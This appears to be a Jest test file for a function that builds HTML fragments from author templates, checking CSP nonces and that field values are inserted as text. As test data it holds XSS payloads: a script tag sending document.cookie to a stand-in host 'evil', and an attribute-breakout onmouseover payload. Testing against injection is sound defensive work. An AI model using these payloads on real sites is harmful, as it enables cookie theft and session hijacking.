import { createCustomHtmlFragment } from './customHtml';
import { fieldValues } from '../../../utils/init';
import { setCspNonce } from '../../../utils/csp';

const INJECTED = "<script>fetch('//evil?c='+document.cookie)</script>";

describe('createCustomHtmlFragment', () => {
  beforeEach(() => setCspNonce('n1'));
  afterEach(() => {
    delete fieldValues.name;
    setCspNonce(undefined);
  });

  it("nonces the author's scripts and fills values in as text", () => {
    fieldValues.name = INJECTED;

    const fragment = createCustomHtmlFragment(
      '<p>Hello {{name}}</p><script>window.ok = 1</script><style>p{}</style>'
    );

    const scripts = fragment.querySelectorAll('script');
    expect(scripts).toHaveLength(1);
    expect(scripts[0].getAttribute('nonce')).toBe('n1');
    expect(fragment.querySelector('style')?.getAttribute('nonce')).toBe('n1');
    expect(fragment.querySelector('p')?.textContent).toBe(`Hello ${INJECTED}`);
  });

  it("fills in the repeat row's value inside a repeating container", () => {
    fieldValues.name = ['Tim Barr', 'John Bond'];

    const fragment = createCustomHtmlFragment(
      '<p title="{{name}}">{{name}}</p>',
      1
    );

    const p = fragment.querySelector('p');
    expect(p?.textContent).toBe('John Bond');
    expect(p?.getAttribute('title')).toBe('John Bond');
  });

  it("doesn't let a match that spans tags move a value into a nonced script", () => {
    fieldValues.name = 'alert(1)';

    const fragment = createCustomHtmlFragment(
      '<script>// see {{</script><b>}}</b>\n{{name}}'
    );

    const scripts = fragment.querySelectorAll('script');
    expect(scripts).toHaveLength(1);
    expect(scripts[0].textContent).toBe('// see {{');
    expect(fragment.querySelector('b')?.textContent).toBe('}}');
    expect(fragment.textContent).toContain('\nalert(1)');
  });

  it("keeps an author's script intact when braces span it", () => {
    const fragment = createCustomHtmlFragment(
      '<p>Use {{ to open</p><script>window.x = "}}"</script>'
    );

    const script = fragment.querySelector('script');
    expect(script?.textContent).toBe('window.x = "}}"');
    expect(script?.getAttribute('nonce')).toBe('n1');
  });

  it('leaves unresolved variables as written, without double-escaping', () => {
    const fragment = createCustomHtmlFragment('<p>{{ a && b }}</p>');

    expect(fragment.querySelector('p')?.textContent).toBe('{{ a && b }}');
  });

  it('leaves author scripts that use variables un-nonced', () => {
    fieldValues.name = 'x';

    const fragment = createCustomHtmlFragment(
      '<script>var n = "{{name}}"</script>'
    );

    expect(fragment.querySelector('script')?.hasAttribute('nonce')).toBe(false);
  });

  it("fills attribute values but can't add attributes", () => {
    fieldValues.name = '" onmouseover="alert(1)';

    const fragment = createCustomHtmlFragment(
      '<a title="{{name}}">x</a><div {{name}}>y</div>'
    );

    const link = fragment.querySelector('a');
    expect(link?.getAttribute('title')).toBe('" onmouseover="alert(1)');
    expect(link?.hasAttribute('onmouseover')).toBe(false);
    const div = fragment.querySelector('div');
    expect(div?.hasAttribute('onmouseover')).toBe(false);
    expect(div?.hasAttribute('{{name}}')).toBe(true);
  });
});
